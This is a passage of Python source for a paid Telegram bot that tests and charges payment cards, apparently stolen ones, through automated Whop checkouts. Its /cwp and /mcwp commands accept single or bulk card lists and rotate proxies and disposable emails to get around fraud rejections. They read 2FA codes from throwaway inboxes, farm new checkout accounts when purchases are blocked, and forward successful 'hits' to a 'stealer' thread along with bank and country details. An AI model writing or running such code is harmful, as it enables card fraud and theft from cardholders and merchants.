    # mail.cx client bound to the same proxy — also the 2fa-OTP inbox reader
    # when Whop challenges the card mid-checkout (see whop.py _handle_2fa).
    email_client = None

    def _otp_msgs(addr):
        nonlocal email_client
        if email_client is None:
            email_client = MailCxMail(proxies=pxy)
        return email_client.get_messages(addr)

    def _otp_body(mid):
        nonlocal email_client
        if email_client is None:
            email_client = MailCxMail(proxies=pxy)
        return email_client.fetch_body(mid)

    meta: dict = {}
    # Whop's fraud stack sometimes rejects the email as "invalid" / "mailbox
    # full" but accepts a fresh one. Rotate emails up to MAX_EMAIL_RETRIES per
    # card before giving up (same as /wp).
    MAX_EMAIL_RETRIES = 5
    attempt = 0
    while True:
        attempt += 1
        try:
            kind, detail = wp_run_checkout(
                checkout_id, parsed, email, pxy,
                poll_budget=budget, on_step=log, meta_out=meta,
                otp_fetcher=_otp_msgs, otp_fetcher_body=_otp_body,
            )
        except Exception as exc:
            kind, detail = "failed", str(exc)[:300]
            log(f"Exception → {kind}: {detail[:120]}")
            break
        # Email rejections come from whop.py's pre-flight (before the card is
        # touched) and are address-level, so rotate the address and retry.
        _dlow = str(detail).lower()
        _retryable = "email_rejected" in _dlow or "disposable" in _dlow
        if not _retryable:
            break
        if attempt >= MAX_EMAIL_RETRIES:
            log(f"Email rejection after {attempt} attempts — giving up")
            break
        new_email = None
        for _ in range(3):
            cand = gen_email()
            if cand and cand != email:
                new_email = cand
                break
        if not new_email:
            log("Email regen failed — cannot retry")
            break
        log(f"Retry {attempt + 1}/{MAX_EMAIL_RETRIES} → new email")
        email = new_email

    if is_stopped(uid) or not _cwp_is_disabled(detail):
        return {"cc": cc_raw, "kind": kind, "detail": detail,
                "email": email, "amount_str": meta.get("amount_str")}

    log("Purchases disabled on this checkout — farming replacement account…")
    if db_id:
        mark_whop_checkout(db_id, "dead", str(detail)[:250])
    try:
        db_id, checkout_id = _cwp_get_checkout_sync(uid, proxy_raw, log)
    except Exception as exc:
        return {"cc": cc_raw, "kind": "failed",
                "detail": f"refarm failed: {str(exc)[:200]}",
                "email": email, "amount_str": meta.get("amount_str")}
    new_email = gen_email()
    meta = {}
    try:
        kind, detail = wp_run_checkout(
            checkout_id, parsed, new_email, pxy,
            poll_budget=budget, on_step=log, meta_out=meta,
            otp_fetcher=_otp_msgs, otp_fetcher_body=_otp_body,
        )
    except Exception as exc:
        kind, detail = "failed", str(exc)[:300]
    return {"cc": cc_raw, "kind": kind, "detail": detail,
            "email": new_email, "amount_str": meta.get("amount_str")}


def _cwp_streamer(status_msg: types.Message, steps: list, stop_kb,
                  footer: str):
    """Live log tail editor for /cwp · /mcwp runs (same UX as /wp)."""
    header = f"{_CWP_TITLE} {E_LOADING}\n{SEP}\n\n"

    async def _stream():
        last = ""
        base_interval = 2.0
        max_interval = 30.0
        interval = 0.4  # first tick fires fast so user sees "Queued…" immediately
        first = True
        while True:
            await asyncio.sleep(interval)
            if first:
                interval = base_interval
                first = False
            snapshot = steps[-12:]
            if not snapshot:
                continue
            body = "\n".join(
                f"{E_BOLT} <code>{html.escape(s)[:180]}</code>" for s in snapshot
            )
            text = header + body + footer
            if text == last:
                continue
            try:
                await status_msg.edit_text(text, parse_mode="HTML", reply_markup=stop_kb)
                last = text
                interval = base_interval
            except RetryAfter as exc:
                wait = min(float(getattr(exc, "timeout", 5)) + 0.5, max_interval)
                await asyncio.sleep(wait)
                interval = min(max(interval * 1.5, wait), max_interval)
            except MessageNotModified:
                last = text
            except Exception:
                interval = min(interval * 1.5, max_interval)

    return _stream


async def _run_cwp_with_stream(message: types.Message, status_msg, steps,
                               stop_kb, uid, runner, outer_timeout, footer):
    """Starts the log streamer, runs `runner` (sync fn) under the 'cwp' gate
    semaphore with a hard timeout, stops the streamer, returns results or
    None after editing status_msg with the failure. Mirrors /wp plumbing."""
    stream_task = asyncio.create_task(
        _cwp_streamer(status_msg, steps, stop_kb, footer)()
    )

    async def _stop_stream():
        stream_task.cancel()
        try:
            await stream_task
        except BaseException:
            pass

    try:
        # ponytail: budgeted from slot acquisition — see _heavy_gate_slotted.
        results = await _heavy_gate_slotted("cwp", runner, outer_timeout)
    except asyncio.TimeoutError:
        await _stop_stream()
        cleanup_user_check(uid)
        await status_msg.edit_text(
            f"{_CWP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗧𝗶𝗺𝗲𝗱 𝗼𝘂𝘁 ({int(outer_timeout)}𝘀)",
            parse_mode="HTML",
        )
        return None
    except Exception as exc:
        await _stop_stream()
        cleanup_user_check(uid)
        await status_msg.edit_text(
            f"{_CWP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗘𝗿𝗿𝗼𝗿 -» <code>{html.escape(str(exc)[:300])}</code>",
            parse_mode="HTML",
        )
        return None
    await _stop_stream()
    stopped_by_user = cleanup_user_check(uid)
    return results, stopped_by_user


async def _cwp_finish(message: types.Message, user, results, gate_label: str):
    """Shared post-run work: credit burn per hit, leaderboard, stealer
    forward, promo hit."""
    charged_count = sum(1 for r in results if r["kind"] == "ok")
    if charged_count > 0:
        deduct = _CWP_CREDIT_COST * charged_count
        try:
            await asyncio.to_thread(consume_checks_bulk, user.id, deduct)
        except Exception:
            pass
        try:
            await asyncio.to_thread(record_charge, user.id, user.username, user.first_name)
        except Exception:
            pass
        for r in results:
            if r["kind"] == "ok":
                asyncio.ensure_future(_forward_hit_to_thread(
                    message.bot, r["cc"],
                    gate_label, "CHARGED",
                    gate_label, str(r.get("amount_str") or "N/A"),
                    user.username or "", STEALER_3DS_THREAD_ID,
                ))
        await _send_promo_hit(
            message.bot, user.username, user.first_name,
            str(next((r.get("amount_str") for r in results if r.get("amount_str")), "N/A")),
            "Charged", gate=gate_label,
        )
    return charged_count


async def cwp_handler(message: types.Message):
    uid = message.from_user.id
    if not await _require_plan(message):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{_CWP_TITLE} {E_FAIL}\n{SEP}\n"
            f"➜ 𝗕𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 <b>𝗢𝗙𝗙</b> {E_WARN}",
            parse_mode="HTML",
        )
        return

    args = message.text.split(maxsplit=1) if message.text else []
    body = args[1].strip() if len(args) > 1 else ""
    card = _parse_card(body) if body else None
    if not card:
        await message.reply(
            f'{_CWP_TITLE} {E_WARN}\n{SEP}\n'
            f'➜ <code>/cwp cc|mm|yy|cvv</code>\n'
            f'➜ 𝗳𝗮𝗿𝗺𝘀 𝗮 𝗪𝗵𝗼𝗽 𝗰𝗵𝗲𝗰𝗸𝗼𝘂𝘁 𝗶𝗻-𝗵𝗼𝘂𝘀𝗲 𝗮𝗻𝗱 𝗵𝗶𝘁𝘀 𝗶𝘁',
            parse_mode="HTML",
        )
        return

    proxy_candidates = await _proxy_candidates_raw_async(uid)
    if not proxy_candidates:
        await message.reply(
            f"{_CWP_TITLE} {E_WARN}\n{SEP}\n"
            f"➜ 𝗔𝗱𝗱 𝗽𝗿𝗼𝘅𝘆 𝘄𝗶𝘁𝗵 <code>/proxy</code>",
            parse_mode="HTML",
        )
        return

    pdata = await asyncio.to_thread(ensure_daily_reset, uid)
    if not pdata or pdata.get("checks_remaining", 0) <= 0:
        await message.reply(
            f"{_CWP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"𝗡𝗼 𝗰𝗿𝗲𝗱𝗶𝘁𝘀 𝗿𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴 𝗳𝗼𝗿 𝘁𝗼𝗱𝗮𝘆",
            parse_mode="HTML",
        )
        return

    settings = get_settings()
    try:
        poll_budget = float(settings.get("wp_poll_budget", os.environ.get("WP_POLL_BUDGET", 600)))
    except (TypeError, ValueError):
        poll_budget = 600.0
    poll_budget = max(60.0, min(poll_budget, 3600.0))
    # worst case: farm attempt + check + disabled-refarm + retry
    outer_timeout = poll_budget * 2 + _CWP_CREATE_TIMEOUT * 2 + 240.0

    init_user_check(uid)
    stop_kb = _stop_button("cwp", uid)
    status_msg = await message.reply(
        f"{_CWP_TITLE} {E_LOADING}\n{SEP}\n\n"
        f"{E_LOADING} <b>𝗣𝗿𝗼𝗰𝗲𝘀𝘀𝗶𝗻𝗴…</b>\n"
        f"{E_BOLT} <b>𝗕𝘂𝗱𝗴𝗲𝘁</b> {E_ARROW} <code>{int(poll_budget)}𝘀 / 𝗰𝗮𝗿𝗱</code>",
        parse_mode="HTML",
        reply_markup=stop_kb,
    )

    steps: list[str] = ["Queued — waiting for worker slot…"]

    def _log(msg):
        steps.append(str(msg))

    def _runner():
        _log("Worker slot acquired — starting")
        proxy_raw = proxy_candidates[0]
        client = None

        def gen_email():
            nonlocal client
            if client is None:
                client = MailCxMail(proxies=_cwp_parse_pxy(proxy_raw))
            email = client.generate_email() or _random_dump_email()
            _log(f"Email → {email}")
            return email

        return [_cwp_run_card_sync(
            uid, card, wp_parse_card(card), proxy_raw,
            gen_email, poll_budget, _log,
        )]

    got = await _run_cwp_with_stream(
        message, status_msg, steps, stop_kb, uid, _runner, outer_timeout,
        f"\n\n{E_BOLT} <b>𝗕𝘂𝗱𝗴𝗲𝘁</b> {E_ARROW} <code>{int(poll_budget)}𝘀 / 𝗰𝗮𝗿𝗱</code>",
    )
    if got is None:
        return
    results, stopped_by_user = got

    user = message.from_user
    uname = f"@{user.username}" if user.username else html.escape(user.first_name or "User")

    r = results[0]
    label, icon = _wp_status_label(r["kind"])
    amt_line = (
        f"{E_BOLT} <b>𝗔𝗺𝗼𝘂𝗻𝘁</b> {E_ARROW} <code>{html.escape(r['amount_str'])}</code>\n"
        if r.get("amount_str") else ""
    )
    text = (
        f"{_CWP_TITLE} {icon}\n{SEP}\n\n"
        f"{E_STAR} <b>𝗖𝗖</b> {E_ARROW} <code>{html.escape(r['cc'])}</code>\n"
        f"{icon} <b>𝗦𝘁𝗮𝘁𝘂𝘀</b> {E_ARROW} <code>{html.escape(label)}</code>\n"
        f"{E_BOLT} <b>𝗗𝗲𝘁𝗮𝗶𝗹</b> {E_ARROW} <code>{html.escape(str(r['detail'])[:200])}</code>\n"
        f"{amt_line}\n"
        f"<b>𝗧𝗼𝗼𝗹</b> {E_ARROW} <code>/cwp</code>\n"
        f"<b>𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆</b> {E_ARROW} {uname} {E_SPARKLE}"
    )
    if stopped_by_user:
        text += f"\n\n{E_WARN} <i>𝗦𝘁𝗼𝗽𝗽𝗲𝗱 𝗯𝘆 𝘂𝘀𝗲𝗿</i>"

    try:
        await status_msg.edit_text(text, parse_mode="HTML")
    except Exception:
        await message.reply(text, parse_mode="HTML")

    await _cwp_finish(message, user, results, "Whop Priv")


async def mcwp_handler(message: types.Message):
    uid = message.from_user.id
    if not await _require_plan(message):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{_CWP_TITLE} {E_FAIL}\n{SEP}\n"
            f"➜ 𝗕𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 <b>𝗢𝗙𝗙</b> {E_WARN}",
            parse_mode="HTML",
        )
        return

    args = message.text.split(maxsplit=1) if message.text else []
    source_text = ""
    if len(args) > 1 and args[1].strip():
        source_text = args[1].strip()
    elif message.reply_to_message and message.reply_to_message.document:
        source_text = await _read_reply_document_text(message)

    mass_limit = min(MAX_MCWP_CARDS, await asyncio.to_thread(_get_mass_limit))
    cards, truncated = extract_cards_from_text(source_text, limit=mass_limit)
    if not cards:
        await message.reply(
            f"{_CWP_TITLE} {E_WARN}\n{SEP}\n"
            f"➜ <code>/mcwp CC|MM|YY|CVV</code>\n"
            f"➜ 𝗿𝗲𝗽𝗹𝘆 𝘁𝗼 <code>.txt</code> • 𝗺𝗮𝘅 <code>{mass_limit}</code> 𝗰𝗮𝗿𝗱𝘀",
            parse_mode="HTML",
        )
        return

    proxy_candidates = await _proxy_candidates_raw_async(uid)
    if not proxy_candidates:
        await message.reply(
            f"{_CWP_TITLE} {E_WARN}\n{SEP}\n"
            f"➜ 𝗔𝗱𝗱 𝗽𝗿𝗼𝘅𝘆 𝘄𝗶𝘁𝗵 <code>/proxy</code>",
            parse_mode="HTML",
        )
        return

    pdata = await asyncio.to_thread(ensure_daily_reset, uid)
    if not pdata or pdata.get("checks_remaining", 0) <= 0:
        await message.reply(
            f"{_CWP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"𝗡𝗼 𝗰𝗿𝗲𝗱𝗶𝘁𝘀 𝗿𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴 𝗳𝗼𝗿 𝘁𝗼𝗱𝗮𝘆",
            parse_mode="HTML",
        )
        return

    settings = get_settings()
    try:
        poll_budget = float(settings.get("wp_poll_budget", os.environ.get("WP_POLL_BUDGET", 600)))
    except (TypeError, ValueError):
        poll_budget = 600.0
    poll_budget = max(60.0, min(poll_budget, 3600.0))

    total = len(cards)
    # worst case: every card refarms once (bounded — pool refills as we go);
    # the lanes share the poll budget, so the halved wall-clock estimate stays
    # an over-estimate (conservative) for any lane count — do not shrink it.
    outer_timeout = poll_budget * ((total + 1) // 2) + _CWP_CREATE_TIMEOUT * 6 + 300.0

    init_user_check(uid)
    stop_kb = _stop_button("mcwp", uid)
    status_msg = await message.reply(
        f"{_CWP_TITLE} {E_LOADING}\n{SEP}\n\n"
        f"{E_LOADING} <b>𝗣𝗿𝗼𝗰𝗲𝘀𝘀𝗶𝗻𝗴…</b>\n"
        f"{E_STAR} <b>𝗖𝗮𝗿𝗱𝘀</b> {E_ARROW} <code>{total}</code>\n"
        f"{E_BOLT} <b>𝗕𝘂𝗱𝗴𝗲𝘁</b> {E_ARROW} <code>{int(poll_budget)}𝘀 / 𝗰𝗮𝗿𝗱</code>\n"
        f"{E_BOLT} <b>𝗖𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝗰𝘆</b> {E_ARROW} <code>{_MCWP_LANES}</code>",
        parse_mode="HTML",
        reply_markup=stop_kb,
    )

    steps: list[str] = ["Queued — waiting for worker slot…"]

    def _log(msg):
        steps.append(str(msg))

    # Live per-hit messages (msh-style): worker threads append charged cards
    # here, an async poster task renders each one as a full hit card with
    # BIN / bank / country as soon as it lands.
    hit_events: list[dict] = []
    hit_cursor = [0]

    user = message.from_user
    uname = f"@{user.username}" if user.username else html.escape(user.first_name or "User")

    def _mcwp_hit_text(r: dict, info: dict) -> str:
        b6 = r["cc"].split("|")[0][:6]
        scheme = (info.get("scheme") or "UNKNOWN").upper()
        btype = (info.get("type") or "UNKNOWN").upper()
        bank = (info.get("bank") or "UNKNOWN").upper()
        country = (info.get("country") or "UNKNOWN").upper()
        emoji = info.get("emoji") or ""
        flag_id = COUNTRY_FLAG_EMOJI_IDS.get(emoji)
        flag = (f'<tg-emoji emoji-id="{flag_id}">{emoji}</tg-emoji>'
                if flag_id else emoji)
        return (
            f'<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> {E_BOLT} <b>𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵</b> {E_OK}\n'
            f"{SEP}\n\n"
            f"<b>𝗖𝗖</b> {E_BOLT} <code>{html.escape(r['cc'])}</code>\n"
            f"{E_BOLT} <b>𝗦𝘁𝗮𝘁𝘂𝘀</b> {E_BOLT} <b>𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗</b>\n"
            f"{E_STAR} <b>𝗥𝗲𝘀𝘂𝗹𝘁</b> {E_BOLT} card added {E_OK}\n\n"
            f"<b>𝗕𝗶𝗻</b> {E_BOLT} {html.escape(b6)} - "
            f"{html.escape(scheme)} - {html.escape(btype)}\n"
            f"<b>𝗕𝗮𝗻𝗸</b> {E_BOLT} {html.escape(bank)}\n"
            f"<b>𝗖𝗼𝘂𝗻𝘁𝗿𝘆</b> {E_BOLT} {html.escape(country)} {flag}\n\n"
            f"<b>𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆</b> {E_BOLT} {uname} {E_SPARKLE}"
        )

    async def _post_hits():
        while True:
            await asyncio.sleep(1.0)
            while hit_cursor[0] < len(hit_events):
                r = hit_events[hit_cursor[0]]
                hit_cursor[0] += 1
                try:
                    info = await lookup_bin_info(r["cc"].split("|")[0][:6]) or {}
                except Exception:
                    info = {}
                try:
                    await message.reply(_mcwp_hit_text(r, info), parse_mode="HTML")
                except Exception:
                    pass

    poster_task = asyncio.create_task(_post_hits())

    def _runner():
        _log(f"Worker slot acquired — {total} card(s) × {_MCWP_LANES} lanes, "
             f"{len(proxy_candidates)} proxy/ies rotating")
        clients: dict[int, object] = {}

        def gen_for(i):
            pi = i % len(proxy_candidates)
            c = clients.get(pi)
            if c is None:
                c = MailCxMail(proxies=_cwp_parse_pxy(proxy_candidates[pi]))
                clients[pi] = c
            email = c.generate_email() or _random_dump_email()
            _log(f"Email → {email}")
            return email

        results_by_idx: dict[int, dict] = {}

        def work(item):
            i, cc = item
            # Staggered start so the lanes don't fire the same instant.
            time.sleep(random.uniform(1.0, 3.0))
            if is_stopped(uid):
                return i, {"cc": cc, "kind": "failed", "detail": "stopped by user"}
            proxy_idx = (i - 1) % len(proxy_candidates)
            prefix = f"[{i}/{total}] "

            def card_log(msg, p=prefix):
                _log(f"{p}{msg}")

            card_log(f"Proxy #{proxy_idx + 1} rotate")
            try:
                parsed = wp_parse_card(cc)
            except ValueError:
                return i, {"cc": cc, "kind": "failed", "detail": "bad card format"}
            r = _cwp_run_card_sync(
                uid, cc, parsed, proxy_candidates[proxy_idx],
                lambda i=i: gen_for(i - 1), poll_budget, card_log,
            )
            if r["kind"] == "ok":
                hit_events.append(r)
            return i, r

        with concurrent.futures.ThreadPoolExecutor(max_workers=_MCWP_LANES) as ex:
            futs = [ex.submit(work, (i, cc)) for i, cc in enumerate(cards, 1)]
            for fut in concurrent.futures.as_completed(futs):
                i, r = fut.result()
                results_by_idx[i] = r
        return [results_by_idx[i] for i in sorted(results_by_idx)]

    got = await _run_cwp_with_stream(
        message, status_msg, steps, stop_kb, uid, _runner, outer_timeout,
        f"\n\n{E_STAR} <b>𝗖𝗮𝗿𝗱𝘀</b> {E_ARROW} <code>{total}</code> · "
        f"{E_BOLT} <b>𝗕𝘂𝗱𝗴𝗲𝘁</b> {E_ARROW} <code>{int(poll_budget)}𝘀 / 𝗰𝗮𝗿𝗱</code> · "
        f"{E_BOLT} <b>𝗖𝗼𝗻𝗰</b> {E_ARROW} <code>{_MCWP_LANES}</code>",
    )
    # Drain pending hit messages before the summary lands.
    drain_deadline = time.time() + 5
    while hit_cursor[0] < len(hit_events) and time.time() < drain_deadline:
        await asyncio.sleep(0.5)
    poster_task.cancel()
    if got is None:
        return
    results, stopped_by_user = got

    user = message.from_user
    uname = f"@{user.username}" if user.username else html.escape(user.first_name or "User")
    charged_count = sum(1 for r in results if r["kind"] == "ok")
    declined = sum(1 for r in results if r["kind"] == "failed")
    other = len(results) - charged_count - declined
    header_icon = E_OK if charged_count else E_FAIL

    lines = [f"{_CWP_TITLE} {header_icon}\n{SEP}\n"]
    for r in results:
        label, ic = _wp_status_label(r["kind"])
        amt_suffix = (
            f" · <code>{html.escape(r['amount_str'])}</code>"
            if r.get("amount_str") else ""
        )
        lines.append(
            f"\n{ic} <code>{html.escape(r['cc'])}</code>\n"
            f"   {E_BOLT} <code>{html.escape(label)}</code>"
            f" · <code>{html.escape(str(r['detail'])[:100])}</code>"
            f"{amt_suffix}\n"
        )
    lines.append(
        f"\n{SEP}\n"
        f"{E_OK} 𝗖𝗵𝗮𝗿𝗴𝗲𝗱: <code>{charged_count}</code> | "
        f"{E_FAIL} 𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱: <code>{declined}</code> | "
        f"{E_WARN} 𝗢𝘁𝗵𝗲𝗿: <code>{other}</code>\n"
        f"{E_BOLT} 𝗧𝗼𝗼𝗹 -» <code>/mcwp</code>\n"
        f"<b>𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆</b> {E_ARROW} {uname} {E_SPARKLE}"
    )
    text = "".join(lines)
    if stopped_by_user:
        text += f"\n\n{E_WARN} <i>𝗦𝘁𝗼𝗽𝗽𝗲𝗱 𝗯𝘆 𝘂𝘀𝗲𝗿</i>"
    if truncated:
        text += f"\n\n{E_WARN} <i>𝗟𝗶𝗺𝗶𝘁 <code>{mass_limit}</code> 𝗰𝗮𝗿𝗱𝘀</i>"

    if len(text) > 3500:
        content = (
            "Mass Whop Priv Results\n"
            f"Processed: {len(results)}/{total}\n"
            f"Charged: {charged_count} | Declined: {declined} | Other: {other}\n\n"
            + "\n".join(
                f"{r['cc']} | {_wp_status_label(r['kind'])[0]} | {str(r['detail'])[:120]}"
                for r in results
            )
        )
        bio = io.BytesIO(content.encode("utf-8", errors="ignore"))
        bio.name = "mcwp_results.txt"
        try:
            await status_msg.delete()
        except Exception:
            pass
        await message.reply_document(types.InputFile(bio), caption=text[:1000],
                                     parse_mode="HTML")
    else:
        try:
            await status_msg.edit_text(text, parse_mode="HTML")
        except Exception:
            await message.reply(text, parse_mode="HTML")

    await _cwp_finish(message, user, results, "Whop Priv")


# ── Bot setup ─────────────────────────────────────────────────────────────────

bot = Bot(token=BOT_TOKEN, connections_limit=500)
storage = MemoryStorage()
dp = Dispatcher(bot, storage=storage)

@dp.errors_handler(exception=MessageNotModified)
async def _ignore_not_modified(update, error):
    return True

@dp.errors_handler(exception=MessageToEditNotFound)
async def _ignore_edit_not_found(update, error):
    return True

@dp.errors_handler(exception=InvalidQueryID)
async def _ignore_invalid_query(update, error):
    return True

dp.middleware.setup(JoinGuardMiddleware())

# FSM message handlers — must be registered BEFORE generic command handlers
dp.register_message_handler(shop_txid_message, state=ShopStates.entering_txid, content_types=["text"])
dp.register_message_handler(planedit_field_handler, state=PlanEditStates.waiting_field_value, content_types=["text"])
dp.register_message_handler(planedit_add_handler, state=PlanEditStates.waiting_add_line, content_types=["text"])
dp.register_message_handler(proxy_add_message, state=ProxyStates.waiting_add, content_types=["text"])
dp.register_message_handler(proxy_add_document, state=ProxyStates.waiting_add, content_types=["document"])
dp.register_message_handler(proxy_remove_message, state=ProxyStates.waiting_remove, content_types=["text"])

dp.register_message_handler(start_handler, commands=["start"])
dp.register_message_handler(proxy_handler, commands=["proxy"])
dp.register_message_handler(gkey_handler, commands=["gkey"])
dp.register_message_handler(redeem_handler, commands=["redeem"])
dp.register_message_handler(bal_handler, commands=["bal"])
dp.register_message_handler(addp_handler, commands=["addp"])
dp.register_message_handler(set_lmt_handler, commands=["set_lmt"])
dp.register_message_handler(log_wp_handler, commands=["log_wp"])
dp.register_message_handler(rmp_handler, commands=["rmp"])
dp.register_message_handler(sys_proxy_handler, commands=["sys_proxy"])
dp.register_message_handler(top_handler, commands=["top"])
dp.register_message_handler(usersp_handler, commands=["usersp"])
dp.register_message_handler(stats_handler, commands=["stats"])
dp.register_message_handler(broad_handler, commands=["broad"])
dp.register_message_handler(spoiler_handler, commands=["spoiler"])
dp.register_message_handler(clean_handler, commands=["clean"])
dp.register_message_handler(split_handler, commands=["split"])
dp.register_message_handler(fbin_handler, commands=["fbin"])
dp.register_message_handler(fco_handler, commands=["fco"])
dp.register_message_handler(fbank_handler, commands=["fbank"])
dp.register_message_handler(feu_handler, commands=["feu"])
dp.register_message_handler(bin_handler, commands=["bin"])
dp.register_message_handler(f_handler, commands=["f"])
dp.register_message_handler(exp_handler, commands=["exp"])
dp.register_message_handler(wp_handler, commands=["wp"])
dp.register_message_handler(cwp_handler, commands=["cwp"])
dp.register_message_handler(mcwp_handler, commands=["mcwp"])

# Shop payment flow callbacks (FSM-aware, must use state="*" to work in any state)
dp.register_callback_query_handler(shop_paid_callback, lambda c: c.data == "shop:paid", state="*")
dp.register_callback_query_handler(shop_cancel_callback, lambda c: c.data == "shop:cancel", state="*")

# Order approve/reject (owner only)
dp.register_callback_query_handler(order_approve_callback, lambda c: c.data and c.data.startswith("shopord:a:"), state="*")
dp.register_callback_query_handler(order_reject_callback, lambda c: c.data and c.data.startswith("shopord:r:"), state="*")

# Buy plan needs FSM access to store plan data
dp.register_callback_query_handler(callback_buy_plan, lambda c: c.data and c.data.startswith("buy:"), state="*")

dp.register_callback_query_handler(verify_join_callback, lambda c: c.data == "verify_join", state="*")

dp.register_callback_query_handler(stop_callback, lambda c: c.data and c.data.startswith("stop:"), state="*")
dp.register_callback_query_handler(fb_callback, lambda c: c.data and c.data.startswith("fb:"), state="*")
dp.register_callback_query_handler(callback_tools_menu, lambda c: c.data == "joined_tools_menu")
dp.register_callback_query_handler(callback_tools_killer, lambda c: c.data == "tools:killer")
dp.register_callback_query_handler(callback_tools_whop, lambda c: c.data == "tools:whop")
dp.register_callback_query_handler(callback_tools_cmds, lambda c: c.data == "tools:cmds")
dp.register_callback_query_handler(callback_tools_back, lambda c: c.data == "tools:back")
dp.register_callback_query_handler(callback_pxy_add, lambda c: c.data == "pxy:add", state="*")
dp.register_callback_query_handler(callback_pxy_remove, lambda c: c.data == "pxy:remove", state="*")
dp.register_callback_query_handler(callback_pxy_exit, lambda c: c.data == "pxy:exit", state="*")
dp.register_callback_query_handler(callback_account, lambda c: c.data == "joined_account")
dp.register_callback_query_handler(callback_back, lambda c: c.data == "joined_back")
dp.register_callback_query_handler(callback_exit, lambda c: c.data == "exit_start")
dp.register_callback_query_handler(callback_add_credits, lambda c: c.data == "add_credits")
dp.register_callback_query_handler(callback_owner_panel, lambda c: c.data == "owner_panel")
dp.register_callback_query_handler(callback_botctl_toggle, lambda c: c.data == "botctl:toggle", state="*")
dp.register_callback_query_handler(callback_botctl_restart, lambda c: c.data == "botctl:restart", state="*")
dp.register_callback_query_handler(callback_planedit, lambda c: c.data and c.data.startswith(PE), state="*")
dp.register_callback_query_handler(usersp_page_callback, lambda c: c.data and c.data.startswith("usersp:"))


async def _on_startup(_dp):
    # Runs inside the actual polling loop, so this binds the big worker pool to
    # the loop the bot really uses (not the import-time loop).
    loop = asyncio.get_event_loop()
    _install_worker_pool(loop)
    logger.info("Worker pool installed on running loop: %d threads", _THREAD_POOL_SIZE)


def _run_polling_with_retries():
    retry_delay = 5
    max_retry_delay = 60
    while True:
        try:
            logger.info("Starting polling loop...")
            executor.start_polling(dp, skip_updates=True, on_startup=_on_startup)
            logger.warning("Polling exited normally, restarting in %ss", retry_delay)
        except KeyboardInterrupt:
            logger.info("Stopping.")
            break
        except Exception:
            logger.exception("Polling crashed. Retrying in %ss", retry_delay)
        time.sleep(retry_delay)
        retry_delay = min(retry_delay * 2, max_retry_delay)


if __name__ == "__main__":
    init_db()
    asyncio.set_event_loop(asyncio.new_event_loop())
    _run_polling_with_retries()
